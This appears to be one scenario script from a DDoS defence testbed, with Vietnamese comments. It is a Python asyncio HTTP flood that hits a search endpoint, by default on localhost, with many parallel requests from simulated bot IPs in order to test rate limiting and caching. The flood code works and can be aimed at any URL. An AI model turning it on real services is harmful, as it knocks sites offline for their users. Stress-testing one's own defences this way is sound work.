"""
Kịch bản 1: Tấn công ngập lụt HTTP phân tán cường độ cao (High-Rate Distributed HTTP Flood - DDoS).
Đặc trưng:
  - Giả lập nhiều nguồn IP bot (mặc định 6 IP: 10.10.0.1 .. 10.10.0.6) qua header X-Simulated-IP.
  - Chia đều tổng số kết nối song song (mặc định 60) cho các bot IP, gửi tốc độ cao vào /api/search.
  - Dùng danh sách 10 từ khóa cố định, KHÔNG gắn tham số né cache (&r=...).
  - Làm nghẽn Origin khi tắt phòng thủ và bị L1 chặn phần lớn bằng 429 + Cache Hit.
"""
import argparse
import asyncio
import random
import time
from collections import Counter
from typing import Optional

import httpx

KEYWORDS = ["Laptop", "Samsung", "Router", "SSD", "Gaming", "Apple", "Cisco", "RAM", "Man hinh", "Dell"]


async def run_attack_s1(
    target_url: str,
    duration: int,
    concurrency: int = 60,
    num_bots: int = 6,
    attacker_ip: Optional[str] = None,
) -> dict:
    if num_bots < 1:
        raise ValueError("num_bots phai >= 1")
    if concurrency < 1:
        raise ValueError("concurrency phai >= 1")

    if num_bots == 1 and attacker_ip:
        bot_ips = [attacker_ip]
    else:
        bot_ips = [f"10.10.0.{i}" for i in range(1, num_bots + 1)]

    status_counts: Counter = Counter()
    end_time = time.monotonic() + duration
    stop_event = asyncio.Event()

    async with httpx.AsyncClient(
        limits=httpx.Limits(max_connections=concurrency + 20, max_keepalive_connections=concurrency),
        timeout=httpx.Timeout(5.0),
    ) as client:

        async def worker(bot_ip: str):
            rng = random.Random()
            while not stop_event.is_set() and time.monotonic() < end_time:
                kw = rng.choice(KEYWORDS)
                url = f"{target_url.rstrip('/')}/api/search?q={kw}&sort=relevance"
                try:
                    resp = await client.get(url, headers={"X-Simulated-IP": bot_ip})
                    status_counts[str(resp.status_code)] += 1
                except httpx.TimeoutException:
                    status_counts["timeout"] += 1
                except httpx.RequestError:
                    status_counts["error"] += 1

        tasks = [
            asyncio.create_task(worker(bot_ips[i % len(bot_ips)]))
            for i in range(concurrency)
        ]
        await asyncio.sleep(duration)
        stop_event.set()
        await asyncio.gather(*tasks, return_exceptions=True)

    total = sum(status_counts.values())
    bot_range = bot_ips[0] if len(bot_ips) == 1 else f"{bot_ips[0]}..{bot_ips[-1]}"
    return {
        "scenario": "S1_Distributed_HTTP_Flood",
        "duration_sec": duration,
        "concurrency": concurrency,
        "num_bots": num_bots,
        "bot_range": bot_range,
        "total_sent": total,
        "attack_rps": round(total / max(1, duration), 2),
        "status_counts": dict(status_counts),
    }


def main():
    parser = argparse.ArgumentParser(description="Kich ban 1 - High-Rate Distributed HTTP Flood (DDoS)")
    parser.add_argument("--target", default="http://127.0.0.1:8080")
    parser.add_argument("--duration", type=int, default=20)
    parser.add_argument("--concurrency", type=int, default=60)
    parser.add_argument("--bots", type=int, default=6, help="So nguon IP bot gia lap (dai 10.10.0.1..10.10.0.N)")
    parser.add_argument("--ip", default=None, help="IP nguon tuy chon, chi dung khi --bots=1")
    args = parser.parse_args()

    if args.bots < 1:
        parser.error("--bots phai >= 1")
    if args.concurrency < 1:
        parser.error("--concurrency phai >= 1")

    if args.bots > 1 and args.ip:
        print(f"[ATTACK S1] Luu y: --ip chi dung khi --bots=1; se su dung dai 10.10.0.1..10.10.0.{args.bots}")

    ip_desc = args.ip if (args.bots == 1 and args.ip) else (
        "10.10.0.1" if args.bots == 1 else f"10.10.0.1..10.10.0.{args.bots}"
    )
    print(
        f"[ATTACK S1] Distributed HTTP Flood -> {args.target}/api/search | "
        f"Bots={args.bots} ({ip_desc}) | C={args.concurrency} | T={args.duration}s"
    )
    res = asyncio.run(
        run_attack_s1(
            args.target,
            args.duration,
            args.concurrency,
            num_bots=args.bots,
            attacker_ip=args.ip,
        )
    )
    print(
        f"[ATTACK S1] Hoan tat: Tong={res['total_sent']} req | {res['attack_rps']} req/s | "
        f"Bots={res['num_bots']} | Status={res['status_counts']}"
    )


if __name__ == "__main__":
    main()
